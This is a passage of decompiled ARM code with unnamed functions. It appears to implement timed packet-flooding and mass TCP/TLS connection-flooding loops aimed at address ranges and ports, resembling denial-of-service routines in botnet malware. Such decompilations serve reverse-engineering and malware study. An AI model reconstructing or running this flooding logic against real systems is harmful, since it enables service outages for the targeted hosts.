            uVar26 = FUN_0004d7e4(0);
            iVar20 = (int)((ulonglong)uVar26 >> 0x20);
            bVar24 = (uint)uVar26 < (uint)lVar25;
            if ((int)(iVar20 - (iVar13 + (uint)bVar24)) < 0 ==
                (SBORROW4(iVar20,iVar13) != SBORROW4(iVar20 - iVar13,(uint)bVar24))) break;
            if ((int)local_20e0 < (int)uVar10) {
              uVar5 = FUN_00048e30();
              FUN_00042624(uVar5,(1 - local_20e0) + uVar11);
              uVar17 = extraout_r1 + local_20e0;
              FUN_0004acb0(auStack_2079 + 1,0,DAT_00012fc8);
              iVar20 = *(int *)(param_1 + 0x1038);
              if (iVar20 < 1) {
                if (uVar17 != 0) goto LAB_00012c60;
                uVar18 = 0x30;
                uVar6 = 0x14;
                uVar17 = uVar18;
                goto LAB_00012ae0;
              }
LAB_00012a98:
              if (iVar20 <= DAT_00012fc8) {
                FUN_0004a5cc(auStack_2079 + 1,param_1 + 0x35,iVar20);
                iVar8 = *(int *)(param_1 + 0x24);
                bVar24 = iVar8 != 0;
                if (bVar24) {
                  iVar8 = iVar20 - uVar17;
                }
                if (iVar8 < 0 != (bVar24 && SBORROW4(iVar20,uVar17))) {
                  if (*(int *)(param_1 + 0x10c0) == 0) {
                    puVar23 = (undefined1 *)((int)local_20a8 + iVar20 + 0x2f);
                    iVar8 = 0;
                    do {
                      FUN_00042624(iVar8,iVar20);
                      iVar8 = iVar8 + 1;
                      puVar23 = puVar23 + 1;
                      *puVar23 = *(undefined1 *)(param_1 + 0x35 + extraout_r1_01);
                    } while (iVar20 + iVar8 < (int)uVar17);
                  }
                  else {
                    puVar23 = (undefined1 *)((int)local_20a8 + iVar20 + 0x2f);
                    do {
                      uVar1 = FUN_00048e30();
                      iVar20 = iVar20 + 1;
                      puVar23 = puVar23 + 1;
                      *puVar23 = uVar1;
                    } while (iVar20 < (int)uVar17);
                  }
                  goto LAB_00012c7c;
                }
                uVar17 = iVar20 + 0x30;
                goto LAB_00012acc;
              }
            }
            else {
              FUN_0004acb0(auStack_2079 + 1,0,DAT_00012fc8);
              iVar20 = *(int *)(param_1 + 0x1038);
              uVar17 = local_20e0;
              if (0 < iVar20) goto LAB_00012a98;
LAB_00012c60:
              puVar23 = auStack_2079;
              uVar18 = 0;
              do {
                uVar1 = FUN_00048e30();
                uVar18 = uVar18 + 1;
                puVar23 = puVar23 + 1;
                *puVar23 = uVar1;
              } while (uVar18 < uVar17);
LAB_00012c7c:
              uVar17 = uVar17 + 0x30;
              if (0x207f < uVar17) {
                uVar17 = 0x2080;
              }
LAB_00012acc:
              uVar18 = uVar17 & 0xffff;
              uVar6 = uVar18 - 0x1c & 0xffff;
LAB_00012ae0:
              local_20a8[1] = FUN_00046a70(uVar18);
              local_208a = FUN_00046a70(uVar6);
              if (*(char *)(param_1 + 0x34) == '\0') {
                local_20f0 = 0;
                do {
                  if (iVar7 < 2) {
                    uVar5 = *(undefined4 *)(param_1 + 4);
                  }
                  else {
                    uVar5 = *(undefined4 *)(param_1 + 0x1170 + local_20f0 * 4);
                  }
                  uVar18 = uVar4;
                  do {
                    FUN_000117ec(uVar2,uVar5,uVar18,local_20a8,uVar17,param_1 + 0x10cc,
                                 *(undefined2 *)(param_1 + 0x28),local_20f8,local_20a8,&local_2094,
                                 &local_208c);
                    uVar18 = uVar18 + 1;
                  } while ((int)uVar18 <= (int)uVar14);
                  local_20f0 = local_20f0 + 1;
                  uVar6 = uVar2;
                } while (local_20f0 < 0x10 && local_20f0 < iVar3);
LAB_00012bc0:
                if (0 < (int)uVar19) goto LAB_00012bcc;
LAB_00012e14:
                uVar17 = 100;
              }
              else {
                uVar18 = FUN_00048104(*(undefined4 *)(param_1 + 0x30));
                cVar16 = *(char *)(param_1 + 0x34);
                if (cVar16 == ' ') {
                  uVar5 = FUN_00046a4c();
                  uVar6 = FUN_000117ec(uVar2,uVar5,uVar4,local_20a8,uVar17,param_1 + 0x10cc,
                                       *(undefined2 *)(param_1 + 0x28),local_20f8,local_20a8,
                                       &local_2094,&local_208c);
                }
                else {
                  uVar9 = -1 << (uint)(byte)(0x20 - cVar16);
                  uVar6 = ~uVar9;
                  uVar22 = uVar6 | uVar18;
                  uVar9 = uVar9 & uVar18;
                  if (cVar16 == '\x1f') {
                    uVar5 = FUN_00046a4c(uVar9);
                    FUN_000117ec(uVar2,uVar5,uVar4,local_20a8,uVar17,param_1 + 0x10cc,
                                 *(undefined2 *)(param_1 + 0x28),local_20f8,local_20a8,&local_2094,
                                 &local_208c);
                    uVar5 = FUN_00046a4c(uVar22);
                    uVar6 = FUN_000117ec(uVar2,uVar5,uVar4,local_20a8,uVar17,param_1 + 0x10cc,
                                         *(undefined2 *)(param_1 + 0x28),local_20f8,local_20a8,
                                         &local_2094,&local_208c);
                  }
                  else {
                    uVar9 = uVar9 + 1;
                    if (uVar9 < uVar22) {
                      do {
                        uVar5 = FUN_00046a4c(uVar9);
                        uVar9 = uVar9 + 1;
                        uVar6 = FUN_000117ec(uVar2,uVar5,uVar4,local_20a8,uVar17,param_1 + 0x10cc,
                                             *(undefined2 *)(param_1 + 0x28),local_20f8,local_20a8,
                                             &local_2094,&local_208c);
                      } while (uVar9 < uVar22);
                    }
                  }
                }
                if (iVar7 < 2) goto LAB_00012bc0;
                puVar21 = (undefined4 *)(param_1 + 0x1174);
                local_20f0 = 1;
                uVar18 = uVar4;
                do {
                  do {
                    FUN_000117ec(uVar2,*puVar21,uVar18,local_20a8,uVar17,param_1 + 0x10cc,
                                 *(undefined2 *)(param_1 + 0x28),local_20f8,local_20a8,&local_2094,
                                 &local_208c);
                    uVar18 = uVar18 + 1;
                  } while ((int)uVar18 <= (int)uVar14);
                  local_20f0 = local_20f0 + 1;
                  puVar21 = puVar21 + 1;
                  uVar18 = uVar4;
                } while (local_20f0 < 0x10 && local_20f0 < iVar3);
                uVar6 = uVar2;
                if ((int)uVar19 < 1) goto LAB_00012e14;
LAB_00012bcc:
                uVar17 = uVar15;
                if ((int)uVar15 < (int)uVar12) {
                  uVar5 = FUN_00048e30(uVar6);
                  FUN_00042624(uVar5,(uVar12 + 1) - uVar15);
                  uVar17 = extraout_r1_00 + uVar15;
                }
              }
              FUN_0004db14(uVar17);
            }
          } while (*(char *)(param_1 + 0x14) != '\0');
        }
      }
      FUN_0004d814(uVar2);
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00012fcc @ 00012fcc
// ---------------------------------------------------------

void FUN_00012fcc(int param_1,int param_2,int param_3,int param_4,int *param_5)

{
  if ((param_2 != 0) && (*(int *)(param_2 + param_4 * 4) != 0)) {
    FUN_000301fc();
    *(undefined4 *)(param_2 + param_4 * 4) = 0;
  }
  if (*(int *)(param_1 + param_4 * 4) != -1) {
    FUN_0004d814();
  }
  *(undefined4 *)(param_1 + param_4 * 4) = *(undefined4 *)(param_1 + (*param_5 + 0x3fffffff) * 4);
  *(undefined4 *)(param_1 + (*param_5 + 0x3fffffff) * 4) = 0xffffffff;
  if (param_2 != 0) {
    *(undefined4 *)(param_2 + param_4 * 4) = *(undefined4 *)(param_2 + (*param_5 + 0x3fffffff) * 4);
    *(undefined4 *)(param_2 + (*param_5 + 0x3fffffff) * 4) = 0;
  }
  if (param_3 != 0) {
    *(undefined1 *)(param_3 + param_4) = *(undefined1 *)(param_3 + *param_5 + -1);
    *(undefined1 *)(param_3 + *param_5 + -1) = 0;
  }
  *param_5 = *param_5 + -1;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013090 @ 00013090
// ---------------------------------------------------------

void FUN_00013090(int param_1,int param_2,int param_3,int *param_4)

{
  if ((param_2 != 0) && (*(int *)(param_2 + param_3 * 4) != 0)) {
    FUN_000301fc();
    *(undefined4 *)(param_2 + param_3 * 4) = 0;
  }
  if (*(int *)(param_1 + param_3 * 4) != -1) {
    FUN_0004d814();
  }
  *(undefined4 *)(param_1 + param_3 * 4) = *(undefined4 *)(param_1 + (*param_4 + 0x3fffffff) * 4);
  *(undefined4 *)(param_1 + (*param_4 + 0x3fffffff) * 4) = 0xffffffff;
  if (param_2 != 0) {
    *(undefined4 *)(param_2 + param_3 * 4) = *(undefined4 *)(param_2 + (*param_4 + 0x3fffffff) * 4);
    *(undefined4 *)(param_2 + (*param_4 + 0x3fffffff) * 4) = 0;
  }
  *param_4 = *param_4 + -1;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00013128 @ 00013128
// ---------------------------------------------------------

int FUN_00013128(undefined4 param_1,int param_2)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int *piVar4;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 uStack_1c;
  
  iVar1 = FUN_00048d70(2,1,0);
  if (iVar1 < 0) {
    return -1;
  }
  local_24 = 1;
  iVar2 = FUN_00048c60(iVar1,1,2,&local_24,4);
  if (-1 < iVar2) {
    if (param_2 != 0) {
      local_20 = 1;
      uStack_1c = 0;
      FUN_00048c60(iVar1,1,0xd,&local_20,8);
    }
    uVar3 = FUN_00043d08(iVar1,3,0);
    if (uVar3 == 0xffffffff) {
      FUN_0004d814(iVar1);
      return -1;
    }
    FUN_00043d08(iVar1,4,uVar3 | 0x800);
    iVar2 = FUN_000464d0(iVar1,param_1,0x10);
    if (iVar2 != -1) {
      return iVar1;
    }
    piVar4 = (int *)FUN_00043ca4();
    if (*piVar4 == 0x73) {
      return iVar1;
    }
  }
  FUN_0004d814(iVar1);
  return -1;
}

// ---------------------------------------------------------
// Function: FUN_00013238 @ 00013238
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_00013238(undefined4 *param_1)

{
  undefined8 uVar1;
  undefined1 uVar2;
  undefined2 uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  int iVar10;
  undefined4 uVar11;
  int *piVar12;
  int extraout_r1;
  int extraout_r1_00;
  uint *puVar13;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  int extraout_r1_06;
  int extraout_r1_07;
  uint *puVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  uint uVar21;
  uint uVar22;
  int iVar23;
  int iVar24;
  undefined1 *puVar25;
  int iVar26;
  uint uVar27;
  undefined1 *puVar28;
  char *pcVar29;
  char *pcVar30;
  bool bVar31;
  longlong lVar32;
  undefined8 uVar33;
  int local_9b0;
  char *local_9ac;
  int local_99c;
  uint local_994;
  uint local_990;
  int local_98c;
  undefined4 *local_988;
  uint local_974;
  uint local_96c;
  int local_958;
  int local_954;
  int local_950 [2];
  undefined8 local_948;
  uint local_940 [32];
  uint local_8c0 [2];
  undefined8 local_8b8;
  undefined4 local_840;
  int local_83c;
  undefined4 uStack_838;
  undefined4 uStack_834;
  uint uStack_40;
  
  iVar15 = param_1[0x4ed];
  if (0x3fff < iVar15) {
    iVar15 = 0x4000;
  }
  if (iVar15 < 1) {
    iVar15 = 1;
  }
  iVar4 = thunk_FUN_000459e4(0x10000);
  iVar5 = thunk_FUN_000459e4(0x100000);
  if (param_1[0x4ec] == 0) {
    if (iVar5 != 0 && iVar4 != 0) {
      local_9b0 = 0;
LAB_000132a8:
      FUN_0004acb0(iVar4,0xff,0x10000);
      uVar16 = (uint)*(ushort *)(param_1 + 6);
      local_958 = 0;
      if ((uVar16 == 0) && (uVar16 = (uint)*(ushort *)((int)param_1 + 0x16), uVar16 == 0)) {
        uVar16 = 0x20;
      }
      uVar17 = (uint)*(ushort *)((int)param_1 + 0x1a);
      local_974 = uVar16;
      local_96c = uVar16;
      if ((uVar17 != 0) && (local_974 = uVar17, local_96c = uVar17, uVar17 <= uVar16)) {
        local_974 = uVar16;
      }
      lVar32 = FUN_0004d7e4(0);
      uVar17 = (uint)(lVar32 + (ulonglong)(uint)param_1[4]);
      iVar18 = (int)(lVar32 + (ulonglong)(uint)param_1[4] >> 0x20);
      iVar19 = param_1[0x43e];
      iVar26 = iVar19;
      if (iVar19 < 1) {
        iVar26 = 1;
      }
      iVar6 = FUN_00048128(*(undefined2 *)((int)param_1 + 2));
      if (iVar6 < (int)param_1[0x43f]) {
        iVar20 = param_1[0x43f] - iVar6;
      }
      else {
        iVar20 = 0;
      }
      iVar20 = iVar20 + 1;
      iVar23 = iVar20 * iVar26;
      if (iVar23 < 1) {
        iVar23 = 1;
      }
      if (param_1[0x4ef] != 0) {
        pcVar29 = (char *)FUN_000440f4(0x4000,1);
        uVar16 = param_1[0x40b];
        if ((int)uVar16 < 1) {
          local_988 = (undefined4 *)0;
        }
        else {
          FUN_0004a5cc(iVar5,(int)param_1 + 0x29,uVar16);
          local_988 = (undefined4 *)uVar16;
          if ((param_1[7] != 0) &&
             (uVar8 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar16 < (int)uVar8)) {
            if (param_1[0x42d] == 0) {
              puVar28 = (undefined1 *)(iVar5 + uVar16);
              do {
                FUN_00042624((int)puVar28 - (int)(iVar5 + uVar16),uVar16);
                puVar25 = puVar28 + 1;
                *puVar28 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_04);
                puVar28 = puVar25;
                local_988 = (undefined4 *)uVar8;
              } while ((undefined1 *)(uVar8 + iVar5) != puVar25);
            }
            else {
              puVar28 = (undefined1 *)(iVar5 + (uVar16 - 1));
              do {
                uVar2 = FUN_00048e30();
                puVar28 = puVar28 + 1;
                *puVar28 = uVar2;
              } while (puVar28 != (undefined1 *)(iVar5 + (uVar8 - 1)));
              local_988 = (undefined4 *)(uint)*(ushort *)((int)param_1 + 0x16);
            }
          }
        }
        uVar1 = DAT_00013e48;
        local_994 = 0;
        local_990 = 0;
        local_99c = 0;
        iVar24 = 0;
LAB_00013aa8:
        do {
          uVar33 = FUN_0004d7e4(0);
          iVar7 = (int)((ulonglong)uVar33 >> 0x20);
          bVar31 = (uint)uVar33 < uVar17;
          if (((int)(iVar7 - (iVar18 + (uint)bVar31)) < 0 ==
               (SBORROW4(iVar7,iVar18) != SBORROW4(iVar7 - iVar18,(uint)bVar31))) ||
             (*(char *)(param_1 + 5) == '\0')) goto LAB_00013e38;
          if (iVar24 < iVar15) {
            local_840 = *param_1;
            local_83c = param_1[1];
            uStack_838 = param_1[2];
            uStack_834 = param_1[3];
            uVar33 = FUN_00042624(local_99c,iVar26);
            FUN_00042624((int)uVar33,iVar20);
            if (iVar19 < 2) {
              local_83c = param_1[1];
            }
            else {
              local_83c = param_1[(int)((ulonglong)uVar33 >> 0x20) + 0x42e];
            }
            uVar3 = FUN_00046a70(iVar6 + extraout_r1_02 & 0xffff);
            local_840 = CONCAT22(uVar3,(undefined2)local_840);
            FUN_00042624(local_99c + 1,iVar23);
            iVar7 = FUN_00013128(&local_840,param_1[0x4f3]);
            if (-1 < iVar7) {
              *(int *)(iVar4 + iVar24 * 4) = iVar7;
              iVar24 = iVar24 + 1;
              local_958 = iVar24;
            }
            FUN_0004acb0(&local_840,0,0x80);
            local_99c = extraout_r1_03;
            if (0 < iVar24) goto LAB_00013b88;
LAB_00013e2c:
            FUN_0004db14(1000);
          }
          else {
            FUN_0004acb0(&local_840,0,0x80);
LAB_00013b88:
            puVar13 = (uint *)(iVar4 + -4);
            puVar14 = puVar13 + iVar24;
            iVar7 = 0;
            uVar16 = 0xffffffff;
            pcVar30 = pcVar29;
            do {
              puVar13 = puVar13 + 1;
              uVar8 = *puVar13;
              if (uVar8 != 0xffffffff) {
                if ((int)uVar16 < (int)uVar8) {
                  uVar16 = uVar8;
                }
                if (*pcVar30 == '\0') {
                  iVar7 = iVar7 + 1;
                  (&local_840)[uVar8 >> 5] = (&local_840)[uVar8 >> 5] | 1 << (uVar8 & 0x1f);
                }
              }
              pcVar30 = pcVar30 + 1;
            } while (puVar13 != puVar14);
            if (uVar16 == 0xffffffff) goto LAB_00013e2c;
            if (iVar7 == 0) {
              FUN_0004db14(DAT_00013e50);
LAB_00013c08:
              FUN_0004d770(local_8c0,0);
              if ((int)(uint)(local_8c0[0] == local_994) <=
                  (int)(local_8c0[1] - (local_990 + (local_8c0[0] < local_994)))) goto LAB_00013c34;
            }
            else {
              local_8c0[0] = 0;
              local_8c0[1] = 0;
              local_8b8 = uVar1;
              iVar7 = FUN_00049130(uVar16 + 1,0,&local_840,0,local_8c0);
              if (iVar7 < 1) goto LAB_00013c08;
              iVar7 = 0;
              do {
                while( true ) {
                  uVar16 = *(uint *)(iVar4 + iVar7 * 4);
                  if ((uVar16 == 0xffffffff) ||
                     (((uint)(&local_840)[uVar16 >> 5] >> (uVar16 & 0x1f) & 1) == 0)) break;
                  local_940[0] = 4;
                  FUN_00046964(uVar16,1,4,local_950,local_940);
                  if (local_950[0] == 0) {
                    if (pcVar29[iVar7] == '\0') {
                      pcVar29[iVar7] = '\x01';
                      if (local_9b0 == 0) {
                        if (local_988 != (undefined4 *)0x0) {
                          FUN_00048c0c(uVar16,iVar5,local_988,0x4000);
                        }
                      }
                      else {
                        iVar24 = *(int *)(local_9b0 + iVar7 * 4);
                        if (iVar24 == 0) {
                          iVar24 = FUN_0003010c(uVar16,0,param_1[0x4eb]);
                          if (iVar24 == 0) goto LAB_00013e74;
                          *(int *)(local_9b0 + iVar7 * 4) = iVar24;
                        }
                        if (local_988 != (undefined4 *)0x0) {
                          FUN_000301a8(iVar24,iVar5,local_988);
                        }
                      }
                    }
                    iVar7 = iVar7 + 1;
                  }
                  else {
LAB_00013e74:
                    FUN_00012fcc(iVar4,local_9b0,pcVar29,iVar7,&local_958);
                  }
                  iVar24 = local_958;
                  if (local_958 <= iVar7) goto LAB_00013de0;
                }
                iVar7 = iVar7 + 1;
              } while (iVar7 < iVar24);
LAB_00013de0:
              FUN_0004d770(local_8c0,0);
              if ((int)(uint)(local_8c0[0] == local_994) <=
                  (int)(local_8c0[1] - (local_990 + (local_8c0[0] < local_994)))) {
                if (iVar24 < 1) {
                  local_994 = local_8c0[0];
                  local_990 = local_8c0[1];
                }
                else {
LAB_00013c34:
                  iVar7 = 0;
                  do {
                    while (iVar9 = FUN_0004813c(*(undefined4 *)(iVar4 + iVar7 * 4),local_940,1,0x42)
                          , iVar9 != 0) {
                      iVar7 = iVar7 + 1;
                      if (iVar24 <= iVar7) {
                        local_994 = local_8c0[0];
                        local_990 = local_8c0[1];
                        goto LAB_00013aa8;
                      }
                    }
                    FUN_00012fcc(iVar4,local_9b0,pcVar29,iVar7,&local_958);
                    iVar24 = local_958;
                  } while (iVar7 < local_958);
                  local_994 = local_8c0[0];
                  local_990 = local_8c0[1];
                }
              }
            }
          }
        } while( true );
      }
      if (param_1[0x4f4] == 0) {
        local_9ac = (char *)0x0;
      }
      else {
        local_9ac = (char *)FUN_000440f4(0x4000,1);
      }
      uVar1 = DAT_000136f8;
      local_99c = 0;
      local_990 = 0;
      local_98c = 0;
      iVar24 = 0;
LAB_000133ac:
      do {
        uVar33 = FUN_0004d7e4(0);
        iVar7 = (int)((ulonglong)uVar33 >> 0x20);
        bVar31 = (uint)uVar33 < uVar17;
        if (((int)(iVar7 - (iVar18 + (uint)bVar31)) < 0 ==
             (SBORROW4(iVar7,iVar18) != SBORROW4(iVar7 - iVar18,(uint)bVar31))) ||
           (*(char *)(param_1 + 5) == '\0')) goto LAB_00013808;
        if (iVar24 < iVar15) {
          local_840 = *param_1;
          local_83c = param_1[1];
          uStack_838 = param_1[2];
          uStack_834 = param_1[3];
          uVar33 = FUN_00042624(local_99c,iVar26);
          FUN_00042624((int)uVar33,iVar20);
          if (iVar19 < 2) {
            local_83c = param_1[1];
          }
          else {
            local_83c = param_1[(int)((ulonglong)uVar33 >> 0x20) + 0x42e];
          }
          uVar3 = FUN_00046a70(iVar6 + extraout_r1 & 0xffff);
          local_840 = CONCAT22(uVar3,(undefined2)local_840);
          FUN_00042624(local_99c + 1,iVar23);
          iVar7 = FUN_00013128(&local_840,param_1[0x4f3]);
          local_99c = extraout_r1_00;
          if (-1 < iVar7) {
            *(int *)(iVar4 + iVar24 * 4) = iVar7;
            local_958 = iVar24 + 1;
          }
        }
        FUN_0004acb0(local_940,0,0x80);
        FUN_0004acb0(local_8c0,0,0x80);
        puVar14 = (uint *)(iVar4 + -4);
        uVar8 = 0xffffffff;
        pcVar29 = local_9ac;
        do {
          puVar14 = puVar14 + 1;
          uVar21 = *puVar14;
          puVar13 = (uint *)(uVar21 & 0x1f);
          if (uVar21 != 0xffffffff) {
            uVar22 = 1 << (int)puVar13;
            uVar27 = uVar21 >> 5;
            puVar13 = &uStack_40 + uVar27;
            if ((param_1[0x4f4] == 0) || (*pcVar29 == '\0')) {
              puVar13 = (uint *)(local_8c0[uVar27] | uVar22);
              local_8c0[uVar27] = (uint)puVar13;
            }
            else {
              local_940[uVar27] = local_940[uVar27] | uVar22;
            }
            if ((int)uVar8 < (int)uVar21) {
              uVar8 = uVar21;
            }
          }
          pcVar29 = pcVar29 + 1;
        } while ((uint *)(iVar4 + iVar15 * 4 + -4) != puVar14);
        if (uVar8 == 0xffffffff) {
          FUN_0004db14(1000);
          iVar24 = local_958;
        }
        else {
          if (param_1[0x4f4] != 0) {
            puVar13 = local_940;
          }
          iVar24 = 0;
          if (param_1[0x4f4] == 0) {
            puVar13 = (uint *)0x0;
          }
          local_950[0] = 0;
          local_950[1] = 0;
          local_948 = uVar1;
          iVar7 = FUN_00049130(uVar8 + 1,puVar13,local_8c0,0,local_950);
          if (0 < iVar7) {
            iVar7 = (1 - uVar16) + local_974;
            do {
              while( true ) {
                local_988 = &local_840;
                uVar8 = *(uint *)(iVar4 + iVar24 * 4);
                iVar9 = iVar24 * 4;
                if (uVar8 != 0xffffffff) break;
LAB_000136bc:
                iVar24 = iVar24 + 1;
LAB_000136c0:
                if (iVar15 <= iVar24) goto LAB_00013594;
              }
              if (((param_1[0x4f4] != 0) && (local_9ac[iVar24] != '\0')) &&
                 ((local_940[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) != 0)) {
                iVar10 = FUN_0004813c(uVar8,local_988,0x800,0x40);
                if (iVar10 < 1) {
                  if (iVar10 != 0) {
LAB_00013fb8:
                    piVar12 = (int *)FUN_00043ca4();
                    if (*piVar12 == 0xb) goto LAB_000136bc;
                  }
                  goto LAB_000137c8;
                }
                uVar21 = param_1[0x40b];
                if ((int)uVar21 < 1) {
                  uVar27 = uVar16;
                  if (uVar16 < local_96c) {
                    uVar11 = FUN_00048e30();
                    FUN_00042624(uVar11,iVar7);
                    uVar27 = extraout_r1_06 + uVar16;
                    if ((int)uVar27 < 1) goto LAB_000139d0;
                  }
                  puVar28 = (undefined1 *)(iVar5 + -1);
                  do {
                    uVar2 = FUN_00048e30();
                    puVar25 = puVar28 + (2 - iVar5);
                    puVar28 = puVar28 + 1;
                    *puVar28 = uVar2;
                  } while ((int)puVar25 < (int)uVar27);
                }
                else {
                  FUN_0004a5cc(iVar5,(int)param_1 + 0x29,uVar21);
                  uVar27 = uVar21;
                  if ((param_1[7] != 0) &&
                     (uVar22 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar21 < (int)uVar22)) {
                    if (param_1[0x42d] == 0) {
                      puVar28 = (undefined1 *)(iVar5 + uVar21);
                      do {
                        FUN_00042624((int)puVar28 - (int)(iVar5 + uVar21),uVar21);
                        puVar25 = puVar28 + 1;
                        *puVar28 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_07);
                        puVar28 = puVar25;
                        uVar27 = uVar22;
                      } while ((undefined1 *)(uVar22 + iVar5) != puVar25);
                    }
                    else {
                      puVar28 = (undefined1 *)(iVar5 + (uVar21 - 1));
                      do {
                        uVar2 = FUN_00048e30();
                        puVar28 = puVar28 + 1;
                        *puVar28 = uVar2;
                      } while ((undefined1 *)(iVar5 + (uVar22 - 1)) != puVar28);
                      uVar27 = (uint)*(ushort *)((int)param_1 + 0x16);
                    }
                  }
                }
LAB_000139d0:
                if ((local_9b0 == 0) || (*(int *)(local_9b0 + iVar9) == 0)) {
                  iVar9 = FUN_00048c0c(uVar8,iVar5,uVar27,DAT_00013e54);
                  if (iVar9 < 1) goto LAB_00013fb8;
                }
                else {
                  uVar8 = FUN_000301a8(*(int *)(local_9b0 + iVar9),iVar5);
                  uVar21 = uVar8 + 2;
                  if (uVar21 != 0) {
                    uVar21 = 1;
                  }
                  if ((uVar21 & uVar8 >> 0x1f) != 0) goto LAB_000137c8;
                }
                goto LAB_000136bc;
              }
              if ((local_8c0[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) goto LAB_000136bc;
              local_840 = 4;
              FUN_00046964(uVar8,1,4,&local_954,local_988);
              if (local_954 != 0) {
                if (local_954 != 0x73 && local_954 != 0xb) goto LAB_000137c8;
                goto LAB_000136bc;
              }
              uVar21 = param_1[0x40b];
              if (0 < (int)uVar21) {
                FUN_0004a5cc(iVar5,(int)param_1 + 0x29,uVar21);
                uVar27 = uVar21;
                if ((param_1[7] != 0) &&
                   (uVar22 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar21 < (int)uVar22)) {
                  if (param_1[0x42d] == 0) {
                    puVar28 = (undefined1 *)(iVar5 + uVar21);
                    do {
                      FUN_00042624((int)puVar28 - (int)(iVar5 + uVar21),uVar21);
                      puVar25 = puVar28 + 1;
                      *puVar28 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_05);
                      puVar28 = puVar25;
                      uVar27 = uVar22;
                    } while ((undefined1 *)(uVar22 + iVar5) != puVar25);
                  }
                  else {
                    puVar28 = (undefined1 *)(iVar5 + (uVar21 - 1));
                    do {
                      uVar2 = FUN_00048e30();
                      puVar28 = puVar28 + 1;
                      *puVar28 = uVar2;
                    } while ((undefined1 *)(iVar5 + (uVar22 - 1)) != puVar28);
                    uVar27 = (uint)*(ushort *)((int)param_1 + 0x16);
                  }
                }
LAB_00013778:
                if (local_9b0 != 0) goto LAB_00013784;
LAB_00013900:
                iVar10 = FUN_00048c0c(uVar8,iVar5,uVar27,DAT_00013700);
                if ((iVar10 < 1) && (piVar12 = (int *)FUN_00043ca4(), *piVar12 != 0xb)) {
LAB_00013934:
                  FUN_0004d814(uVar8);
                  iVar10 = local_958 + 0x3fffffff;
                  local_958 = local_958 + -1;
                  *(undefined4 *)(iVar4 + iVar9) = *(undefined4 *)(iVar4 + iVar10 * 4);
                  *(undefined4 *)(iVar4 + iVar10 * 4) = 0xffffffff;
                }
                else {
                  if (param_1[0x4f4] == 0) {
                    if (param_1[0x4f1] != 0) goto LAB_000136bc;
                    goto LAB_00013934;
                  }
LAB_00013960:
                  local_9ac[iVar24] = '\x01';
                  iVar24 = iVar24 + 1;
                }
                goto LAB_000136c0;
              }
              uVar27 = uVar16;
              if (uVar16 < local_96c) {
                uVar11 = FUN_00048e30();
                FUN_00042624(uVar11,iVar7);
                uVar27 = extraout_r1_01 + uVar16;
                if ((int)uVar27 < 1) goto LAB_00013778;
              }
              puVar28 = (undefined1 *)(iVar5 + -1);
              do {
                uVar2 = FUN_00048e30();
                puVar25 = puVar28 + (2 - iVar5);
                puVar28 = puVar28 + 1;
                *puVar28 = uVar2;
              } while ((int)puVar25 < (int)uVar27);
              if (local_9b0 == 0) goto LAB_00013900;
LAB_00013784:
              iVar10 = *(int *)(local_9b0 + iVar9);
              if (iVar10 == 0) {
                iVar10 = FUN_0003010c(uVar8,0,param_1[0x4eb]);
                if (iVar10 == 0) goto LAB_000137c8;
                *(int *)(local_9b0 + iVar9) = iVar10;
              }
              uVar8 = FUN_000301a8(iVar10,iVar5,uVar27);
              uVar21 = uVar8 + 2;
              if (uVar21 != 0) {
                uVar21 = 1;
              }
              if ((uVar21 & uVar8 >> 0x1f) == 0) {
                if (param_1[0x4f4] == 0) {
                  if (param_1[0x4f1] != 0) goto LAB_000136bc;
                  goto LAB_000137c8;
                }
                goto LAB_00013960;
              }
LAB_000137c8:
              FUN_00013090(iVar4,local_9b0,iVar24,&local_958);
            } while (iVar24 < iVar15);
          }
LAB_00013594:
          FUN_0004d770(&local_840,0);
          iVar24 = local_958;
          if (((int)(uint)(local_840 == local_990) <=
               (int)(local_83c - (local_98c + (uint)(local_840 < local_990)))) &&
             (local_990 = local_840, local_98c = local_83c, 0 < local_958)) {
            iVar7 = 0;
            do {
              while (iVar9 = FUN_0004813c(*(undefined4 *)(iVar4 + iVar7 * 4),&local_954,1,0x42),
                    iVar9 != 0) {
                iVar7 = iVar7 + 1;
                if (iVar24 <= iVar7) {
                  local_990 = local_840;
                  local_98c = local_83c;
                  goto LAB_000133ac;
                }
              }
              FUN_00013090(iVar4,local_9b0,iVar7,&local_958);
              iVar24 = local_958;
            } while (iVar7 < local_958);
            local_990 = local_840;
            local_98c = local_83c;
          }
        }
      } while( true );
    }
  }
  else {
    local_9b0 = FUN_000440f4(0x4000,4);
    if (iVar5 == 0 || iVar4 == 0) goto LAB_00013860;
    if (local_9b0 != 0) goto LAB_000132a8;
  }
  local_9b0 = 0;
  goto LAB_00013860;
LAB_00013e38:
  thunk_FUN_00044ac8(pcVar29);
  goto LAB_00013814;
LAB_00013808:
  thunk_FUN_00044ac8(local_9ac);
LAB_00013814:
  if (0 < iVar24) {
    piVar12 = (int *)(iVar4 + -4);
    iVar15 = 0;
    do {
      piVar12 = piVar12 + 1;
      iVar26 = *piVar12;
      if (iVar26 != -1) {
        if ((local_9b0 != 0) && (*(int *)(local_9b0 + iVar15 * 4) != 0)) {
          FUN_000301fc();
        }
        FUN_0004d814(iVar26);
      }
      iVar15 = iVar15 + 1;
    } while (iVar15 != iVar24);
  }
LAB_00013860:
  thunk_FUN_00044ac8(iVar4);
  thunk_FUN_00044ac8(iVar5);
  thunk_FUN_00044ac8(local_9b0);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001417c @ 0001417c
// ---------------------------------------------------------

